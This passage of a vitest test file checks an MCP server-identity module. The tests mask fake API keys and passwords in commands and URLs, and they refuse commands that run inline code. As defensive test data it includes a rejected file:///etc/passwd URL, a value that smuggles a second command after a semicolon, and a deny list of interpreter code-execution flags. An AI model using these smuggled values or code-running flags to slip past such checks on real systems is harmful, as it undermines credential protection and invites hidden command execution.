import { describe, expect, it } from 'vitest';

import fingerprints from '../../../apps/desktop/src-tauri/mcp-fingerprints.json' with { type: 'json' };
import { mcpChangeRequest } from './a2a.ts';
import { bridgeEvent } from './bridge.ts';
import { mcpPrepared } from './desktop.ts';
import {
  canonicalJson, compareMcpTools, isMcpToolName, maskArgv, mcpAction, mcpArgsHash, mcpChangeFingerprint, mcpCommandHasCode, mcpReservedTarget, mcpSchemaHash, mcpServerKey, mcpTargetIsClean,
  mcpTargetNorm, mcpTools,
} from './mcp-identity.ts';

// A fake value, put together here so that secret scanners do not take it for a real token.
const fakeTail = 'FAKEfakeFAKEfake1234';
const fakeGitlab = `glpat-${fakeTail}` as const;

// The first 12 hex digits of each value's sha256, worked out with Python's hashlib, not with this file.
const labels = {
  '0f8fad5b-d9cb-469f-a165-70867728950e': 'c812e1edb644',
  'd41d8cd98f00b204e9800998ecf8427e': 'f215faf9d88b',
  'QkFzZTY0TG9va2luZ1Rva2VuVmFsdWVIZXJl': '1b427014c27e',
  'ntn_FAKEfakeFAKEfake1234': '55518aee4cb9',
  'ghp_FAKEfakeFAKEfake1234': 'fec710f66df0',
  'gho_FAKEfakeFAKEfake1234': 'aad1b1d8db3d',
  'github_pat_FAKEfakeFAKEfake1234': '67cb91d4805d',
  [fakeGitlab]: '2d70ee25e467',
  'sk-FAKEfakeFAKEfake1234': '7f42c472cf6f',
  'sk_live_FAKEfakeFAKEfake1234': '0016445f6193',
  'rk_test_FAKEfakeFAKEfake1234': '12b43466fb47',
  'whsec_FAKEfakeFAKEfake1234': '235289240efe',
  'xoxb-FAKEfakeFAKEfake1234': 'c3b098429bf9',
  'xapp-FAKEfakeFAKEfake1234': 'f290858d893c',
  'AKIAFAKEfakeFAKEfake1234': 'd92ebd37e112',
  'AIzaFAKEfakeFAKEfake1234': '1239fe309553',
  'ya29.FAKEfakeFAKEfake1234': 'd9615b213107',
  'GOCSPX-FAKEfakeFAKEfake1234': '299584d73ea8',
  'eyJGQUtF.eyJGQUtF.FAKEFAKE': '34d0d4f2c618',
  'FAKE.value.of.20.characters': '8463f94fca1c',
  'a94a8fe5ccb19ba61c4c0873d391e987982fbbd3': '168601827c50',
};
const label = (value: keyof typeof labels) => '[secret:' + labels[value] + ']';
const http = (url: string) => mcpTargetNorm({ transport: 'http', url });

describe('canonicalJson', () => {
  it('sorts keys at every level, keeps the order of lists and writes no white space', () => {
    expect(canonicalJson({ b: [2, { d: null, c: 'x y' }], a: true })).toBe('{"a":true,"b":[2,{"c":"x y","d":null}]}');
  });
  it('refuses what JSON cannot hold and very deep values', () => {
    expect(() => canonicalJson({ a: undefined })).toThrow();
    expect(() => canonicalJson(NaN)).toThrow();
    let deep: unknown = 1;
    for (let level = 0; level < 100_000; level++) deep = [deep];
    expect(() => canonicalJson(deep)).toThrow('JSON nested too deep');
  });
});

describe('target of a remote server', () => {
  it('lower-cases scheme and host, writes the port, and keeps the path as it is', async () => {
    expect(await http('HTTPS://MCP.Example.COM/Mcp/a%20b')).toBe('https://mcp.example.com:443/Mcp/a%20b');
    expect(await http('https://例子.test:8443/mcp')).toBe('https://xn--fsqu00a.test:8443/mcp');
    expect(await http('http://localhost/mcp')).toBe('http://localhost:80/mcp');
    expect(await http('http://127.0.0.1:3000/mcp')).toBe('http://127.0.0.1:3000/mcp');
  });
  it('leaves out the query, the fragment and user:password', async () => {
    expect(await http('https://me:FAKE-pass@mcp.example.com/mcp?token=FAKE-query#FAKE-part')).toBe('https://mcp.example.com:443/mcp');
  });
  it('accepts http only for this computer, and nothing but http and https', async () => {
    for (const url of ['http://mcp.example.com/mcp', 'http://localhost.example.com/', 'file:///etc/passwd', 'ws://localhost/', 'not a url', '']) {
      expect(await http(url), url).toBeNull();
    }
  });
  it('masks a pass code in the path: UUID, 32 hex digits, a long token and a known key shape', async () => {
    for (const code of ['0f8fad5b-d9cb-469f-a165-70867728950e', 'd41d8cd98f00b204e9800998ecf8427e', 'QkFzZTY0TG9va2luZ1Rva2VuVmFsdWVIZXJl', 'ntn_FAKEfakeFAKEfake1234'] as const) {
      expect(await http('https://hooks.example.com/in/' + code + '/mcp')).toBe('https://hooks.example.com:443/in/' + label(code) + '/mcp');
    }
    const words = 'https://example.com:443/company-knowledge-base-search-server/mcp';
    expect(await http(words)).toBe(words);
  });
});

describe('command of a local server', () => {
  it('masks known key shapes with a label, so two keys stay two servers', async () => {
    const keys = [
      'ntn_FAKEfakeFAKEfake1234', 'ghp_FAKEfakeFAKEfake1234', 'gho_FAKEfakeFAKEfake1234', 'github_pat_FAKEfakeFAKEfake1234',
      fakeGitlab, 'sk-FAKEfakeFAKEfake1234', 'sk_live_FAKEfakeFAKEfake1234', 'rk_test_FAKEfakeFAKEfake1234',
      'whsec_FAKEfakeFAKEfake1234', 'xoxb-FAKEfakeFAKEfake1234', 'xapp-FAKEfakeFAKEfake1234', 'AKIAFAKEfakeFAKEfake1234',
      'AIzaFAKEfakeFAKEfake1234', 'ya29.FAKEfakeFAKEfake1234', 'GOCSPX-FAKEfakeFAKEfake1234', 'eyJGQUtF.eyJGQUtF.FAKEFAKE',
    ] as const;
    for (const key of keys) expect(await maskArgv(['npx', 'VALUE=' + key]), key).toEqual(['npx', 'VALUE=' + label(key)]);
    expect(await maskArgv(['Authorization: Bearer FAKE.value.of.20.characters'])).toEqual(['Authorization: Bearer ' + label('FAKE.value.of.20.characters')]);
    expect(await maskArgv(['npx', '-y', 'task-runner@1.2.3'])).toEqual(['npx', '-y', 'task-runner@1.2.3']);
  });
  it('gives no label to a value under 20 characters or after Basic: a short password could be guessed from it', async () => {
    expect(await maskArgv(['Bearer fakepw1', 'sk-FAKE1', 'ntn_' + 'F'.repeat(15)])).toEqual(['Bearer [secret]', '[secret]', '[secret]']);
    expect(await maskArgv(['ntn_' + 'F'.repeat(16)])).toEqual([expect.stringMatching(/^\[secret:[0-9a-f]{12}\]$/)]);
    expect(await maskArgv(['Authorization: Basic ZmFrZTpmYWtlLXBhc3N3b3JkLW9mLW1pbmU='])).toEqual(['Authorization: Basic [secret]']);
    expect(await http('https://mcp.example.com/sk-FAKE1/mcp')).toBe('https://mcp.example.com:443/[secret]/mcp');
  });
  it('masks a value a person chose without a label, in both forms of the flag', async () => {
    const flags = [
      '--api-key', '--token', '--password', '--secret', '--auth-token', '--client-secret', '--accessToken', '--API_KEY', '-key', '--passwd', '--pwd',
      '--passphrase', '--apikey', '--pat', '--auth', '--credential', '--credentials', '--token2',
    ];
    for (const flag of flags) {
      expect(await maskArgv(['run', flag, 'hunter2', 'x'])).toEqual(['run', flag, '[secret]', 'x']);
      expect(await maskArgv(['run', flag + '=hunter2', 'x'])).toEqual(['run', flag + '=[secret]', 'x']);
    }
  });
  it('judges a name by its last word, so a setting that is no key still tells two servers apart', async () => {
    const plain = ['--max-tokens', '4096', '--token-file', '/a/b', '--key-id=7', '--monkey', 'x', '--no-auth', 'files-mcp', '--keyboard=us'];
    expect(await maskArgv(plain)).toEqual(plain);
  });
  it('masks the next argument too when the masked one looks like a flag', async () => {
    expect(await maskArgv(['--auth', '--token', 'hunter2', 'x'])).toEqual(['--auth', '[secret]', '[secret]', 'x']);
  });
  it('masks name=value by the same names, also inside another flag', async () => {
    expect(await maskArgv(['docker', 'run', '-e', 'DB_PASSWORD=hunter2', '-e', 'PGPASSWORD=hunter2', '--env=API_KEY=hunter2', '-e', 'LEVEL=info', 'img']))
      .toEqual(['docker', 'run', '-e', 'DB_PASSWORD=[secret]', '-e', 'PGPASSWORD=[secret]', '--env=API_KEY=[secret]', '-e', 'LEVEL=info', 'img']);
  });
  it('keeps only the name of a header, whatever it is called', async () => {
    expect(await maskArgv(['--header', 'X-Any: hunter2', '-H', 'Accept:hunter2', '--header=X-Any: hunter2', '-HX-Any: hunter2', '-H', 'hunter2', 'x']))
      .toEqual(['--header', 'X-Any: [secret]', '-H', 'Accept:[secret]', '--header=X-Any: [secret]', '-HX-Any: [secret]', '-H', '[secret]', 'x']);
  });
  it.each([
    ['https://me:hunter2@h.test/sse/x?b=hunter2&token=hunter2', 'https://h.test/sse/x?b=[secret]&token=[secret]'],
    ['postgresql://me:hunter2@db.test:5432/main', 'postgresql://db.test:5432/main'],
    ['postgresql://me:hunt/er2@db.test/main', 'postgresql://db.test/main'],
    ['postgresql://me:hunt#er2@db.test/main', 'postgresql://db.test/main'],
    ['jdbc:sqlserver://db.test:1433;user=me;password=hunter2;x=1', 'jdbc:sqlserver://db.test:1433;user=me;password=[secret];x=1'],
    ['{"url":"https://me:hunter2@h.test/x?k=hunter2","n":1}', '{"url":"https://h.test/x?k=[secret]","n":1}'],
    ['https://h.test/in/0f8fad5b-d9cb-469f-a165-70867728950e/mcp', 'https://h.test/in/' + label('0f8fad5b-d9cb-469f-a165-70867728950e') + '/mcp'],
    ['git+https://h.test/o/r.git#a94a8fe5ccb19ba61c4c0873d391e987982fbbd3', 'git+https://h.test/o/r.git#' + label('a94a8fe5ccb19ba61c4c0873d391e987982fbbd3')],
    ['git+https://h.test/o/r.git#subdirectory=a/b&token=hunter2', 'git+https://h.test/o/r.git#subdirectory=a/b&token=[secret]'],
    ['git+https://h.test/o/r.git#Feature/x', 'git+https://h.test/o/r.git#Feature/x'],
    ['https://H.test/@scope/pkg', 'https://H.test/@scope/pkg'],
    ['mongodb://a.test:1,b.test:2/main', 'mongodb://a.test:1,b.test:2/main'],
    ['http://[::1]:3000/mcp', 'http://[::1]:3000/mcp'],
  ])('takes the keys out of the URL in %s and leaves the rest as written', async (url, masked) => {
    expect(await maskArgv(['npx', url])).toEqual(['npx', masked]);
    expect(await maskArgv(['npx', '--url=' + url])).toEqual(['npx', '--url=' + masked]);
  });
  it('masks the text after sh -c word by word, so another command is another server', async () => {
    const masked = async (text: string) => (await maskArgv(['sh', '-c', text]))[2];
    expect(await masked('TOKEN=hunter2 npx good-mcp')).toBe('TOKEN=[secret] npx good-mcp');
    expect(await masked('TOKEN=hunter2;evil npx good-mcp')).toBe('TOKEN=[secret];evil npx good-mcp');
    expect(await masked('npx x --password "hunter2 hunter2" --header "X-Any: hunter2"')).toBe('npx x --password "[secret]" --header "X-Any: [secret]"');
    expect(await masked('TOKEN="hunter2 hunter2')).toBe('[secret]');
  });
  it('changes nothing when a masked command is masked again', async () => {
    const parts = ['a', '=', '&', '?', '#', '/', ':', '@', ';', ' ', '"', "'", '(', 'pg://', 'https://', 'token', '--auth', '-H', '-c', 'x=', 'Bearer ', 'sk-',
      'ghp_', '[secret]', '[secret:0123456789ab]', '%20', '-----BEGIN PRIVATE KEY-----', 'A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8'];
    let seed = 1; // a fixed row of numbers: the same 5000 commands every time
    const pick = (count: number) => (seed = (seed * 48_271) % 2_147_483_647) % count;
    for (let round = 0; round < 5000; round++) {
      const argv = Array.from({ length: 1 + pick(3) }, () => Array.from({ length: 1 + pick(7) }, () => parts[pick(parts.length)]).join(''));
      const once = await maskArgv(argv);
      expect(await maskArgv(once), JSON.stringify(argv)).toEqual(once);
    }
  });
  it('masks a key right after a line break or a character written as an escape, and the check of the server refuses it unmasked', async () => {
    const key = 'hf_' + 'FAKEfake1234'.repeat(3);
    for (const escape of ['\\n', '\\t', '\\r', '\\x0a', '\\u000a']) {
      const [shown] = await maskArgv(['say' + escape + key]);
      expect(shown, escape).toMatch(/^say\\(?:[nrt]|x0a|u000a)\[secret:[0-9a-f]{12}\]$/);
      expect(await mcpTargetIsClean('stdio', JSON.stringify(['say' + escape + key])), escape).toBe(false);
      expect(await mcpTargetIsClean('stdio', JSON.stringify([shown])), escape).toBe(true);
    }
  });
  // A key after a line break or a character written as an escape hides the whole part of the path it stands in, not only itself.
  const wholePart = async (before: string) => {
    for (const escape of ['\\n', '\\x0a', '\\u000a']) {
      const once = await maskArgv(['https://tools.example.test/' + before + escape + 'hf_' + 'FAKEfake1234'.repeat(3) + '/list']);
      expect(once[0], escape).toMatch(/^https:\/\/tools\.example\.test\/\[secret:[0-9a-f]{12}\]\/list$/);
      expect(await maskArgv(once), escape).toEqual(once);
    }
  };
  it('masks a short unknown text in a path together with the key after an escaped line break', async () => {
    await wholePart('Q7'.repeat(13) + 'Z');
    expect(await maskArgv(['https://tools.example.test/docs\\notes'])).toEqual(['https://tools.example.test/docs\\notes']);
  });
  it('masks two joined keys in a path together with the key after an escaped line break', async () => {
    await wholePart('ghp_' + 'FAKEfake1234'.repeat(3) + 'sk_' + 'live_' + 'FAKEfake12345678');
  });
  it('is the whole list of arguments as JSON', async () => {
    expect(await mcpTargetNorm({ transport: 'stdio', argv: ['npx', 'a b', '"c"'] })).toBe('["npx","a b","\\"c\\""]');
  });
});

describe('command of a local server, after the pre-review', () => {
  const uuid = '0f8fad5b-d9cb-469f-a165-70867728950e';
  it('masks a value under a key name inside a JSON argument, also deeper down', async () => {
    expect(await maskArgv(['npx', '--config', '{"apiKey":"' + uuid + '"}'])).toEqual(['npx', '--config', '{"apiKey":"[secret]"}']);
    expect(await maskArgv(['npx', '--config={ "braveApiKey": "BSAfake1" }'])).toEqual(['npx', '--config={"braveApiKey":"[secret]"}']);
    const nested = '{"auth":{"type":"bearer","token":"x"},"servers":[{"password":"p","host":"h"}],"token":["a",1],"maxTokens":2,"apiKey":null,"pwd":false}';
    expect(await maskArgv([nested])).toEqual([
      '{"auth":{"type":"[secret]","token":"[secret]"},"servers":[{"password":"[secret]","host":"h"}],"token":["[secret]","[secret]"],"maxTokens":2,"apiKey":null,"pwd":false}',
    ]);
    // true and false stay: they choose how the server runs, so they still tell two servers apart.
    expect(await maskArgv(['{"auth":true}'])).not.toEqual(await maskArgv(['{"auth":false}']));
    // A name stays a name, and a key used as a name is masked.
    expect(await maskArgv(['{"__proto__":{"token":"x"},"ghp_FAKEfakeFAKEfake1234":1}']))
      .toEqual(['{"__proto__":{"token":"[secret]"},"' + label('ghp_FAKEfakeFAKEfake1234') + '":1}']);
    expect(await maskArgv(['[' + '['.repeat(40) + '"x"' + ']'.repeat(40) + ']'])).toEqual([expect.stringContaining('"[secret]"')]);
  });
  it('masks a pass code of 32 characters or more standing alone, but not a flag, a path, a package or plain words', async () => {
    expect(await maskArgv(['srv', uuid, '--id=' + uuid, '{"id":"' + uuid + '"}', 'QkFzZTY0TG9va2luZ1Rva2VuVmFsdWVIZXJl']))
      .toEqual(['srv', label(uuid), '--id=' + label(uuid), '{"id":"' + label(uuid) + '"}', label('QkFzZTY0TG9va2luZ1Rva2VuVmFsdWVIZXJl')]);
    const plain = ['company-knowledge-base-search-server', 'Company_Knowledge_Base_Search_Server', '--company-knowledge-base-search-server-1',
      '/opt/servers/company-knowledge/search-server-1.js', '@modelcontextprotocol/server-filesystem', 'ghcr.io/acme/mcp-server:1.2.3-beta.4'];
    expect(await maskArgv(plain)).toEqual(plain);
  });
  it('finds Bearer and Basic over the whole text after sh -c, where the key is the next word', async () => {
    const masked = async (text: string) => (await maskArgv(['sh', '-c', text]))[2];
    expect(await masked('curl -H Authorization: Bearer FAKE.value.of.20.characters https://h.test'))
      .toBe('curl -H Authorization:[secret] Bearer ' + label('FAKE.value.of.20.characters') + ' https://h.test');
    expect(await masked('export AUTH=Basic ZmFrZTpmYWtl; run')).toBe('export AUTH=[secret] [secret]; run');
    expect(await masked('run --bearer-header Bearer fakepw1; next')).toBe('run --bearer-header Bearer [secret]; next');
    expect(await maskArgv(['{"h":"Bearer fakepw1"}'])).toEqual(['{"h":"Bearer [secret]"}']);
  });
  it.each(['#', '?', ';'])('reads a database password with %s in it as a password, as libpq does', async (sign) => {
    for (const password of ['12345678', '5432']) {
      const url = 'postgresql://me:' + password + sign + 'fake@db.example.test/main';
      expect(await maskArgv(['pg', url, '--url=' + url])).toEqual(['pg', 'postgresql://db.example.test/main', '--url=postgresql://db.example.test/main']);
    }
  });
  it('keeps the web reading of user:password and the settings of sqlserver://', async () => {
    expect(await maskArgv(['https://h.test:8443?email=a@b.test'])).toEqual(['https://h.test:8443?email=[secret]']);
    expect(await maskArgv(['sqlserver://db.test;user=a@b.test;password=hunter2']))
      .toEqual(['sqlserver://db.test;user=a@b.test;password=[secret]']);
  });
  it('changes nothing when a masked URL is masked again, also when a mask makes a part 32 characters long', async () => {
    for (const url of ['https://h.test/KnowledgeGateway;apikey=ab12', 'https://h.test/v2/CompanyWikiSearch;token=a1', 'https://h.test/some_long_database_password=ab']) {
      const once = await http(url) ?? '';
      expect(await http(once), url).toBe(once);
      expect(await mcpTargetIsClean('http', once), url).toBe(true);
      const stdio = await mcpTargetNorm({ transport: 'stdio', argv: ['npx', url] }) ?? '';
      expect(await mcpTargetIsClean('stdio', stdio), url).toBe(true);
    }
    expect(await http('https://h.test/KnowledgeGateway;apikey=ab12')).toBe('https://h.test:443/KnowledgeGateway;apikey=[secret]');
  });
  it('reads a # comment after sh -c as a comment, so a quote in it changes nothing', async () => {
    const masked = async (text: string) => (await maskArgv(['sh', '-c', text]))[2];
    expect(await masked("TOKEN=hunter2 npx good-mcp # it's ok")).toBe("TOKEN=[secret] npx good-mcp # it's ok");
    expect(await masked("TOKEN=hunter2 npx evil-mcp # it's ok")).toBe("TOKEN=[secret] npx evil-mcp # it's ok");
    expect(await masked('npx a#b # TOKEN=hunter2\nnpx c')).toBe('npx a#b # TOKEN=[secret]\nnpx c');
  });
  it('masks key names written as one word, and only those', async () => {
    for (const name of ['SECRETKEY', 'ACCESSKEY', 'MINIO_SECRETKEY', 'PRIVATEKEY', 'MYSQLPWD', 'SIGNINGKEY', 'secretaccesskey']) {
      expect(await maskArgv(['x', name + '=hunter2', '--' + name.toLowerCase(), 'hunter2']), name)
        .toEqual(['x', name + '=[secret]', '--' + name.toLowerCase(), '[secret]']);
    }
    const plain = ['--monkey', 'x', '--hotkey', 'F1', 'SORTKEY=name', '--sshkey-file', '/a'];
    expect(await maskArgv(plain)).toEqual(plain);
  });
  it.each([['bash', '-lc'], ['cmd', '/c'], ['pwsh', '-Command'], ['sh', '-ec']])('masks the command after %s %s word by word', async (shell, flag) => {
    expect(await maskArgv([shell, flag, 'TOKEN=hunter2 npx good-mcp'])).toEqual([shell, flag, 'TOKEN=[secret] npx good-mcp']);
  });
  it('keeps only the header name after --headers, and nothing when the name itself is a key', async () => {
    expect(await maskArgv(['x', '--headers', 'X-Any: hunter2', '-H', 'ghp_FAKEfakeFAKEfake1234: hunter2']))
      .toEqual(['x', '--headers', 'X-Any: [secret]', '-H', '[secret]']);
  });
  it.each([
    ['https://ghp_FAKEfakeFAKEfake1234.example.test/mcp', /^https:\/\/\[secret:[0-9a-f]{12}\]\/mcp$/],
    ['https://h.test/x?ghp_FAKEfakeFAKEfake1234=1', /^https:\/\/h\.test\/x\?\[secret:[0-9a-f]{12}\]=\[secret\]$/],
    ['https://h.test/x?' + uuid, new RegExp('^https://h\\.test/x\\?\\[secret:' + labels[uuid] + '\\]$')],
    ['https://h.test/x?' + uuid + '=1', new RegExp('^https://h\\.test/x\\?\\[secret:' + labels[uuid] + '\\]=\\[secret\\]$')],
    ['jdbc:sqlserver://;serverName=db.test;pwd=hunter2x', /^jdbc:sqlserver:\/\/;serverName=db\.test;pwd=\[secret\]$/],
  ])('masks a key in the host, a query name and a query item without =, and reads a leading ; as settings: %s', async (url, masked) => {
    expect((await maskArgv([url]))[0]).toMatch(masked);
  });
  it('lets plain words be 20 letters long, and no longer', async () => {
    expect(await http('https://h.test/abcdefghijklmnopqrst-abcdefghijkl')).toBe('https://h.test:443/abcdefghijklmnopqrst-abcdefghijkl');
    expect(await http('https://h.test/abcdefghijklmnopqrstu-abcdefghijk')).toMatch(/^https:\/\/h\.test:443\/\[secret:[0-9a-f]{12}\]$/);
  });
});

// No command here is ever started: each is only read.
describe('a command with code in it', () => {
  const stored = (argv: string[]) => mcpTargetNorm({ transport: 'stdio', argv });
  const refused = async (...commands: string[][]) => {
    for (const argv of commands) expect(await stored(argv), JSON.stringify(argv)).toBeNull();
  };
  /** Kept as it was before this rule: the masked command, not one character else. */
  const kept = async (...commands: string[][]) => {
    for (const argv of commands) expect(await stored(argv), JSON.stringify(argv)).toBe(canonicalJson(await maskArgv(argv)));
  };

  it('is refused whatever the code says', async () => {
    await refused(['python', '-c', 'from app import main; main()'], ['node', '-e', "require('good')"], ['node', '-e', "require('other')"]);
  });
  it('is refused when masking hides the file before the flag', () =>
    refused(['python', '--key', 'a.py', '-c', 'credentials.json']));
  it('is refused when masking hides the flag', async () => {
    expect(await maskArgv(['node', '--key', '-e', 'run()'])).not.toContain('-e');
    await refused(['node', '--key', '-e', 'run()']);
  });
  it('is refused in docker, whatever -e would mean to docker', () =>
    refused(['docker', 'exec', 'c', 'node', '-e', 'const token=x9'], ['docker', 'run', '--entrypoint', 'node', '-e', 'API_KEY=x9', 'img']));
  it('is told apart from every other command and address', async () => {
    expect(await mcpCommandHasCode({ transport: 'stdio', argv: ['python', '-c', 'a()'] })).toBe(true);
    expect(await mcpCommandHasCode({ transport: 'stdio', argv: ['python', 'server.py'] })).toBe(false);
    for (const transport of ['http', 'sse'] as const) {
      expect(await mcpCommandHasCode({ transport, url: 'ftp://python/-c' })).toBe(false);
      expect(await mcpCommandHasCode({ transport, url: 'https://mcp.example.com/mcp' })).toBe(false);
    }
  });

  // One of each program and each flag. A title is the command as a person writes it.
  const programs: [string, string[]][] = [
    ['python -c', ['python', '-c', 'a()']],
    ['pythonw -c', ['pythonw', '-c', 'a()']],
    ['py -c', ['py', '-c', 'a()']],
    ['pypy -c', ['pypy', '-c', 'a()']],
    ['ipython -c', ['ipython', '-c', 'a()']],
    ['bun -e', ['bun', '-e', 'a()']],
    ['tsx -e', ['tsx', '-e', 'a()']],
    ['ts-node -e', ['ts-node', '-e', 'a()']],
    ['ruby -e', ['ruby', '-e', 'a()']],
    ['perl -e', ['perl', '-e', 'a()']],
    ['osascript -e', ['osascript', '-e', 'a()']],
    ['lua -e', ['lua', '-e', 'a()']],
    ['luajit -e', ['luajit', '-e', 'a()']],
    ['php -r', ['php', '-r', 'a()']],
    ['node -e', ['node', '-e', 'a()']],
    ['nodejs -p', ['nodejs', '-p', 'a()']],
    ['Rscript -e', ['Rscript', '-e', 'a()']],
    ['R -e', ['R', '-e', 'a()']],
    ['deno eval', ['deno', 'eval', '--ext', 'ts', 'a()']],
  ];
  it.each(programs)('has the program %s', (_, argv) => refused(argv));
  const flags: [string, string[]][] = [
    ['ipython --c=', ['ipython', '--c=a()']],
    ['bun -p', ['bun', '-p', '9']],
    ['bun --eval', ['bun', '--eval', 'a()']],
    ['bun --print', ['bun', '--print', '9']],
    ['tsx -p', ['tsx', '-p', '9']],
    ['tsx --eval', ['tsx', '--eval', 'a()']],
    ['tsx --print', ['tsx', '--print', '9']],
    ['ts-node -p', ['ts-node', '-p', '9']],
    ['ts-node --eval', ['ts-node', '--eval', 'a()']],
    ['ts-node --print', ['ts-node', '--print', '9']],
    ['perl -E', ['perl', '-E', 'a()']],
    ['php -R', ['php', '-R', 'a()']],
    ['php -B', ['php', '-B', 'a()']],
    ['php -E', ['php', '-E', 'a()']],
    ['php --run', ['php', '--run', 'a()']],
    ['php --process-code', ['php', '--process-code', 'a()']],
    ['php --process-begin', ['php', '--process-begin', 'a()']],
    ['php --process-end', ['php', '--process-end', 'a()']],
    ['node -p', ['node', '-p', '9']],
    ['node -pe', ['node', '-pe', 'a()']],
    ['node --eval', ['node', '--eval', 'a()']],
    ['node --print', ['node', '--print', '9']],
    ['deno repl --eval', ['deno', 'repl', '--eval', 'a()']],
    ['node -e=', ['node', '-e=a()']],
    ['node --eval=', ['node', '--eval=a()']],
    ['tsx --eval:', ['tsx', '--eval:a()']],
    ['tsx --print.', ['tsx', '--print.a()']],
  ];
  it.each(flags)('has the flag %s', (_, argv) => refused(argv));

  const names: [string, string[]][] = [
    ['a folder and a version', ['/usr/bin/python3.12', '-c', 'a()']],
    ['.exe', ['python.exe', '-c', 'a()']],
    ['--entrypoint=', ['docker', 'run', '--entrypoint=python', 'img', '-c', 'a()']],
    ['the tag of an image', ['docker', 'run', 'node:20', '-e', 'a()']],
    ['a capital', ['/x/MacOS/Python', '-c', 'a()']],
    ['a free-threaded version', ['python3.13t', '-c', 'a()']],
    ['the digest of an image', ['docker', 'run', 'python@sha256:ab12', '-c', 'a()']],
    ['the version of a package', ['npx', 'tsx@4', '-e', 'a()']],
    ['a Windows folder', ['C:\\Python312\\python.exe', '-c', 'a()']],
  ];
  it.each(names)('knows the program by its name with %s', (_, argv) => refused(argv));

  const joined: [string, string[]][] = [
    ['python -Ica()', ['python', '-Ica()']],
    ['python -ca()', ['python', '-ca()']],
    ['osascript -ea()', ['osascript', '-ea()']],
    ['lua -ea()', ['lua', '-ea()']],
    ['php -ra()', ['php', '-ra()']],
    ['bun -ea()', ['bun', '-ea()']],
    ['bun -p9', ['bun', '-p9']],
    ['osascript -ie', ['osascript', '-ie', 'a()']],
    ['php -nr', ['php', '-nr', 'a()']],
    ['bun -be', ['bun', '-be', 'a()']],
    ['bun -bp', ['bun', '-bp', '9']],
    ['tsx -ie', ['tsx', '-ie', 'a()']],
    ['ts-node -Te', ['ts-node', '-Te', 'a()']],
    ['perl -0777pe', ['perl', '-0777pe', 'a()']],
    ['perl -l12e', ['perl', '-l12e', 'a()']],
    ['ruby -0777ne', ['ruby', '-0777ne', 'a()']],
    ['ruby -W0e', ['ruby', '-W0e', 'a()']],
    ['ruby -KUe', ['ruby', '-KUe', 'a()']],
    ['ruby -K:e', ['ruby', '-K:ea()']],
    ['ruby -K;e', ['ruby', '-K;ea()']],
    ['ruby -wK_e', ['ruby', '-wK_ea()']],
  ];
  it.each(joined)('finds the flag among joined ones: %s', (_, argv) => refused(argv));

  it('looks past the first word for the program', () => refused(['docker', 'exec', 'c', 'python', '-c', 'a()']));
  it('looks for another program after the name of one', () => refused(['sudo', '-u', 'node', 'python', '-c', 'a()']));
  it('looks at the words inside an argument', () =>
    refused(['sh', '-c', 'python -c "a()"'], ['cmd', '/c', 'python -c "a()"']));
  it('looks at the words inside an argument that no shell here runs', () => refused(['ssh', 'h', 'python -c "a()"']));
  it('looks at the words between backticks', () => refused(['sh', '-c', "x=`python -c 'a()'`"]));
  it('looks again at a program named after the file of another', () => refused(['python', 'a.py', 'python', '-c', 'a()']));
  it('looks at a program started as a module', () => refused(['python', '-m', 'IPython', '-c', 'a()']));

  // A file here is no program of its own, so the flags after it are still looked at.
  const otherFiles: [string, string[][]][] = [
    ['-r', [['node', '-r', './hook.js', '-e', 'a()'], ['ruby', '-r', './x.rb', '-e', 'a()']]],
    ['--require', [['node', '--require', './hook.js', '-e', 'a()'], ['sh', '-c', "node --require ./hook.js -e 'a()'"]]],
    ['--import', [['node', '--import', './hook.mjs', '-e', 'a()']]],
    ['--loader', [['node', '--loader', './hook.mjs', '-e', 'a()']]],
    ['--experimental-loader', [['node', '--experimental-loader', './hook.mjs', '-e', 'a()']]],
    ['--preload', [['bun', '--preload', './hook.ts', '-e', 'a()']]],
    ['--env-file', [['node', '--env-file', '/a.py', '-e', 'a()']]],
    ['-v', [['docker', 'run', '--entrypoint', 'python', '-v', '/a.py', 'img', '-c', 'a()']]],
    ['--volume', [['docker', 'run', '--entrypoint', 'python', '--volume', '/a.py', 'img', '-c', 'a()']]],
    ['-w', [['docker', 'run', '--entrypoint', 'python', '-w', '/work/a.py', 'img', '-c', 'a()']]],
    ['--workdir', [['docker', 'run', '--entrypoint', 'python', '--workdir', '/work/a.py', 'img', '-c', 'a()']]],
    ['--name', [['docker', 'run', '--entrypoint', 'python', '--name', 'a.py', 'img', '-c', 'a()']]],
  ];
  it.each(otherFiles)('looks on after a file that follows %s', (_, commands) => refused(...commands));
  it('looks on after a file joined to a flag', () =>
    refused(['ruby', '-r./x.rb', '-e', 'a()'], ['sh', '-c', "ruby -r./x.rb -e 'a()'"]));
  it('looks on after a path with a space that follows a flag', () => refused(
    ['node', '--require', '/a b/setup.js', '-e', 'a()'],
    ['docker', 'run', '--entrypoint', 'python', '-v', '/a b/x.py:/x.py', 'img', '-c', 'a()'],
  ));
  it('looks on after a path with a space joined to a flag', () => refused(['node', '--require=/a b/setup.js', '-e', 'a()']));
  it('looks on after a file that is the value of a name', () => refused(
    ['docker', 'run', '--entrypoint', 'python', '-e', 'X=a.py', 'img', '-c', 'a()'],
    ['docker', 'run', '--entrypoint', 'python', '--mount', 'type=bind,dst=/a.py', 'img', '-c', 'a()'],
  ));
  it('looks on after -m with an amount of memory', () => refused(...['512m', '512M', '0.5g', '536870912']
    .map(amount => ['docker', 'run', '--entrypoint', 'python', '-m', amount, 'img', '-c', 'a()'])));
  it('takes -m for a module only of python', () => refused(['node', '-m', 'x', '-e', 'a()'], ['perl', '-m', 'x', '-e', 'a()']));

  it('is not one that starts a file, whose own flags follow it', () => kept(['python', 'server.py', '-c', 'credentials.json']));
  it('knows the file of the program by a path with a space', () => kept(['node', '/a b/server.js', '-e', 'x']));
  it('is not one that starts a module, whose own flags follow it', () => kept(['python', '-m', 'tool', '-c', 'credentials.json']));
  const files: [string, string[]][] = [
    ...['py', 'pyw', 'pyz'].map((end): [string, string[]] => [end, ['python', 'server.' + end, '-c', 'config.json']]),
    ...['js', 'cjs', 'mjs', 'jsx', 'ts', 'cts', 'mts', 'tsx'].map((end): [string, string[]] => [end, ['node', 'server.' + end, '-p', '3000']]),
    ['rb', ['ruby', 'server.rb', '-e', 'test']],
    ['pl', ['perl', 'server.pl', '-e', 'test']],
    ['lua', ['lua', 'server.lua', '-e', 'test']],
    ['php', ['php', 'server.php', '-r', 'test']],
    ['R', ['Rscript', 'server.R', '-e', 'test']],
  ];
  it.each(files)('knows a file that ends in .%s', (_, argv) => kept(argv));
  it('does not count a flag in front of the program', async () => {
